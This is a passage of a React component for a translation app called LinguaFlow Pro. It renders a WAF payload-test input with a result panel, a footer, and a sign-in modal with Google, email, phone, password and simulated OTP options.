              </div>

              {/* Custom payload test box */}
              <div className="space-y-3 pt-2 border-t border-slate-100 dark:border-slate-800">
                <label className="text-xs font-semibold text-slate-700 dark:text-slate-300">Custom Attack Payload Sandbox</label>
                <div className="flex gap-3">
                  <input
                    type="text"
                    value={testPayload}
                    onChange={(e) => setTestPayload(e.target.value)}
                    placeholder="Enter custom payload to test WAF defense..."
                    className="flex-1 bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-xl px-4 py-2.5 text-xs font-mono text-slate-900 dark:text-slate-100 focus:outline-none focus:ring-2 focus:ring-indigo-500"
                  />
                  <button
                    onClick={() => runSecurityTest("custom", testPayload)}
                    disabled={testLoading}
                    className="px-6 py-2.5 bg-indigo-600 hover:bg-indigo-700 text-white rounded-xl text-xs font-semibold transition-all shadow-md shadow-indigo-600/20 disabled:opacity-50"
                  >
                    {testLoading ? "Testing..." : "Fire Test"}
                  </button>
                </div>
              </div>

              {/* Test Result Display */}
              {testResult && (
                <div className={`p-5 rounded-2xl border ${
                  testResult.blocked
                    ? "bg-emerald-50/50 dark:bg-emerald-950/30 border-emerald-200 dark:border-emerald-900/50"
                    : "bg-amber-50/50 dark:bg-amber-950/30 border-amber-200 dark:border-amber-900/50"
                } space-y-2`}>
                  <div className="flex items-center justify-between">
                    <div className="flex items-center gap-2">
                      {testResult.blocked ? (
                        <ShieldCheck className="w-5 h-5 text-emerald-600 dark:text-emerald-400" />
                      ) : (
                        <AlertTriangle className="w-5 h-5 text-amber-600 dark:text-amber-400" />
                      )}
                      <span className={`text-xs font-bold ${testResult.blocked ? "text-emerald-700 dark:text-emerald-300" : "text-amber-700 dark:text-amber-300"}`}>
                        {testResult.blocked ? "WAF Firewall Successfully Blocked & Neutralized Attack!" : "Request Passed Security Inspection"}
                      </span>
                    </div>
                    <span className="text-[11px] text-slate-400 font-mono">{new Date(testResult.timestamp).toLocaleTimeString()}</span>
                  </div>
                  <div className="text-xs text-slate-700 dark:text-slate-300 font-mono bg-white/80 dark:bg-slate-900/80 p-3 rounded-xl border border-slate-100 dark:border-slate-800">
                    {testResult.reason}
                  </div>
                </div>
              )}
            </div>
          </div>
        )}
      </main>

      {/* Footer */}
      <footer className="mt-auto border-t border-slate-200 dark:border-slate-800 py-6 text-center text-xs text-slate-400">
        LinguaFlow Pro · Powered by Gemini Live API & Neural Translation
      </footer>

      {/* Auth Modal */}
      {showAuthModal && (
        <div className="fixed inset-0 z-50 bg-black/60 backdrop-blur-sm flex items-center justify-center p-4">
          <div className="bg-white dark:bg-slate-900 rounded-3xl max-w-md w-full border border-slate-200 dark:border-slate-800 p-8 shadow-2xl space-y-6 relative">
            <button
              onClick={() => setShowAuthModal(false)}
              className="absolute top-6 right-6 text-slate-400 hover:text-slate-600 dark:hover:text-slate-200 text-sm font-bold"
            >
              ✕
            </button>

            <div className="text-center space-y-2">
              <div className="w-12 h-12 rounded-2xl bg-indigo-600 text-white flex items-center justify-center mx-auto shadow-md">
                <Languages className="w-6 h-6" />
              </div>
              <h2 className="text-xl font-bold text-slate-900 dark:text-slate-100">
                {authMode === "login" ? "Welcome Back" : "Create Your Account"}
              </h2>
              <p className="text-xs text-slate-500 dark:text-slate-400">
                Sign in with Google, phone number, or email to sync your translations.
              </p>
            </div>

            {/* Mode switch tabs */}
            <div className="flex bg-slate-100 dark:bg-slate-800 p-1 rounded-xl">
              <button
                onClick={() => setAuthMode("login")}
                className={`flex-1 py-2 text-xs font-semibold rounded-lg transition-all ${
                  authMode === "login" ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm" : "text-slate-500"
                }`}
              >
                Sign In
              </button>
              <button
                onClick={() => setAuthMode("signup")}
                className={`flex-1 py-2 text-xs font-semibold rounded-lg transition-all ${
                  authMode === "signup" ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm" : "text-slate-500"
                }`}
              >
                Sign Up
              </button>
            </div>

            {/* Google Sign In Button */}
            <button
              onClick={handleGoogleAuth}
              className="w-full py-3 px-4 bg-white dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-2xl font-semibold text-xs text-slate-800 dark:text-slate-200 hover:bg-slate-50 dark:hover:bg-slate-750 transition-all flex items-center justify-center gap-3 shadow-xs"
            >
              <svg className="w-4 h-4" viewBox="0 0 24 24">
                <path fill="#4285F4" d="M23.745 12.27c0-.7-.06-1.4-.19-2.07H12v4.51h6.6c-.29 1.52-1.14 2.82-2.4 3.68v3.05h3.88c2.27-2.09 3.66-5.17 3.66-9.17z"/>
                <path fill="#34A853" d="M12 24c3.24 0 5.95-1.08 7.93-2.91l-3.88-3.05c-1.08.72-2.45 1.16-4.05 1.16-3.13 0-5.78-2.11-6.73-4.96H1.18v3.15C3.17 21.32 7.23 24 12 24z"/>
                <path fill="#FBBC05" d="M5.27 14.24c-.25-.72-.38-1.49-.38-2.24s.13-1.52.38-2.24V6.61H1.18C.43 8.13 0 9.87 0 12s.43 3.87 1.18 5.39l4.09-3.15z"/>
                <path fill="#EA4335" d="M12 4.75c1.77 0 3.35.61 4.6 1.8l3.42-3.42C17.95 1.19 15.24 0 12 0 7.23 0 3.17 2.68 1.18 6.61l4.09 3.15c.95-2.85 3.6-4.96 6.73-4.96z"/>
              </svg>
              Continue with Google
            </button>

            <div className="flex items-center gap-4 text-xs text-slate-400">
              <div className="flex-1 h-px bg-slate-200 dark:bg-slate-800"></div>
              <span>or continue with</span>
              <div className="flex-1 h-px bg-slate-200 dark:bg-slate-800"></div>
            </div>

            {/* Email / Phone & Password / OTP Form */}
            <form onSubmit={handleAuthSubmit} className="space-y-4">
              <div className="flex gap-2">
                <button
                  type="button"
                  onClick={() => setAuthCredentialType("email")}
                  className={`flex-1 py-1.5 text-xs font-medium rounded-lg border ${
                    authCredentialType === "email"
                      ? "border-indigo-600 bg-indigo-50 dark:bg-indigo-950/50 text-indigo-600 dark:text-indigo-400"
                      : "border-slate-200 dark:border-slate-700 text-slate-500"
                  }`}
                >
                  Email
                </button>
                <button
                  type="button"
                  onClick={() => setAuthCredentialType("phone")}
                  className={`flex-1 py-1.5 text-xs font-medium rounded-lg border ${
                    authCredentialType === "phone"
                      ? "border-indigo-600 bg-indigo-50 dark:bg-indigo-950/50 text-indigo-600 dark:text-indigo-400"
                      : "border-slate-200 dark:border-slate-700 text-slate-500"
                  }`}
                >
                  Phone Number
                </button>
              </div>

              <div className="space-y-1">
                <label className="text-xs font-semibold text-slate-700 dark:text-slate-300">
                  {authCredentialType === "email" ? "Email Address" : "Phone Number"}
                </label>
                <input
                  type={authCredentialType === "email" ? "email" : "tel"}
                  placeholder={authCredentialType === "email" ? "name@example.com" : "+1 (555) 000-0000"}
                  value={authIdentifier}
                  onChange={(e) => setAuthIdentifier(e.target.value)}
                  required
                  className="w-full bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-xl px-4 py-2.5 text-xs text-slate-900 dark:text-slate-100 focus:outline-none focus:ring-2 focus:ring-indigo-500"
                />
              </div>

              <div className="flex bg-slate-100 dark:bg-slate-800 p-1 rounded-lg text-xs">
                <button
                  type="button"
                  onClick={() => setAuthAuthMethod("password")}
                  className={`flex-1 py-1 font-medium rounded-md transition-all ${
                    authAuthMethod === "password" ? "bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm" : "text-slate-500"
                  }`}
                >
                  Password
                </button>
                <button
                  type="button"
                  onClick={() => setAuthAuthMethod("otp")}
                  className={`flex-1 py-1 font-medium rounded-md transition-all ${
                    authAuthMethod === "otp" ? "bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm" : "text-slate-500"
                  }`}
                >
                  OTP Code
                </button>
              </div>

              {authAuthMethod === "password" ? (
                <div className="space-y-1">
                  <label className="text-xs font-semibold text-slate-700 dark:text-slate-300">Password</label>
                  <input
                    type="password"
                    placeholder="••••••••"
                    value={authPassword}
                    onChange={(e) => setAuthPassword(e.target.value)}
                    required
                    className="w-full bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-xl px-4 py-2.5 text-xs text-slate-900 dark:text-slate-100 focus:outline-none focus:ring-2 focus:ring-indigo-500"
                  />
                </div>
              ) : (
                <div className="space-y-3">
                  {!otpSent ? (
                    <button
                      type="button"
                      onClick={() => {
                        if (!authIdentifier.trim()) {
                          alert("Please enter your email or phone number first.");
                          return;
                        }
                        setOtpSent(true);
                      }}
                      className="w-full py-2.5 bg-slate-100 dark:bg-slate-800 hover:bg-slate-200 dark:hover:bg-slate-700 text-indigo-600 dark:text-indigo-400 rounded-xl font-semibold text-xs transition-colors"
                    >
                      Send 6-Digit OTP
                    </button>
                  ) : (
                    <div className="space-y-1">
                      <div className="flex items-center justify-between text-xs">
                        <label className="font-semibold text-slate-700 dark:text-slate-300">Enter OTP Code</label>
                        <span className="text-indigo-600 dark:text-indigo-400 font-medium">Code sent! (Simulated: 123456)</span>
                      </div>
                      <input
                        type="text"
                        maxLength={6}
                        placeholder="123456"
                        value={otpCode}
                        onChange={(e) => setOtpCode(e.target.value)}
                        className="w-full bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-xl px-4 py-2.5 text-center tracking-widest font-mono text-base text-slate-900 dark:text-slate-100 focus:outline-none focus:ring-2 focus:ring-indigo-500"
                      />
                    </div>
                  )}
                </div>
              )}

              <button
                type="submit"
                className="w-full py-3 bg-indigo-600 hover:bg-indigo-700 text-white rounded-2xl font-semibold text-xs transition-all shadow-md shadow-indigo-600/25"
              >
                {authMode === "login" ? "Sign In" : "Create Account"}
              </button>
            </form>
          </div>
        </div>
      )}
    </div>
  );
}
